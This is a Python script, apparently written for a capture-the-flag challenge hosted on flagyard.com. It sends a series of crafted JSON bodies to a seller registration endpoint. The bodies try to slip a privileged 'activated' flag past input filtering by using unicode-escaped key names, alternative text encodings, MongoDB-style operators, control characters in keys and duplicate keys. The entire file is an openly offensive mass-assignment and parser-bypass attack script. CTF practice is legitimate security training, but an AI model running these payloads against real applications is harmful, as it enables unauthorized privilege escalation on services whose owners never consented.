import requests

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

def test_seller_payload(name, data_bytes, content_type="application/json"):
    headers = {"Content-Type": content_type}
    r = requests.post(f"{BASE_URL}/register/seller", data=data_bytes, headers=headers)
    print(f"[{name}] -> Status: {r.status_code}, Response: {r.text[:120]}")
    return r.status_code == 200

# 1. Unicode Escapes
test_seller_payload("Unicode \\u0061", b'{"username": "uni1", "password": "pass", "bio": "bio", "\\u0061ctivated": true}')
test_seller_payload("Unicode \\u0041 (A)", b'{"username": "uni2", "password": "pass", "bio": "bio", "\\u0041ctivated": true}')

# 2. Encodings (UTF-16, UTF-32, etc.)
raw_json = '{"username": "enc_utf16", "password": "pass", "bio": "bio", "activated": true}'
test_seller_payload("UTF-16LE", raw_json.encode('utf-16le'), "application/json; charset=utf-16le")
test_seller_payload("UTF-16BE", raw_json.encode('utf-16be'), "application/json; charset=utf-16be")
test_seller_payload("UTF-32LE", raw_json.encode('utf-32le'), "application/json; charset=utf-32le")

# 3. BSON / MongoDB Data Types
test_seller_payload("BSON $boolean", b'{"username": "bson1", "password": "pass", "bio": "bio", "activated": {"$boolean": true}}')
test_seller_payload("BSON $type", b'{"username": "bson2", "password": "pass", "bio": "bio", "activated": {"$type": "bool"}}')

# 4. Control Chars & Spaces in Key Name
test_seller_payload("Key with space", b'{"username": "sp1", "password": "pass", "bio": "bio", "activated ": true}')
test_seller_payload("Key with tab", b'{"username": "tab1", "password": "pass", "bio": "bio", "activated\\t": true}')
test_seller_payload("Key with null", b'{"username": "null1", "password": "pass", "bio": "bio", "activated\\u0000": true}')

# 5. Duplicate keys combinations
test_seller_payload("Dup true then false", b'{"username": "dup1", "password": "pass", "bio": "bio", "activated": true, "activated": false}')
test_seller_payload("Dup false then true", b'{"username": "dup2", "password": "pass", "bio": "bio", "activated": false, "activated": true}')
test_seller_payload("Dup unicode and normal", b'{"username": "dup3", "password": "pass", "bio": "bio", "\\u0061ctivated": true, "activated": false}')
test_seller_payload("Dup normal and unicode", b'{"username": "dup4", "password": "pass", "bio": "bio", "activated": false, "\\u0061ctivated": true}')
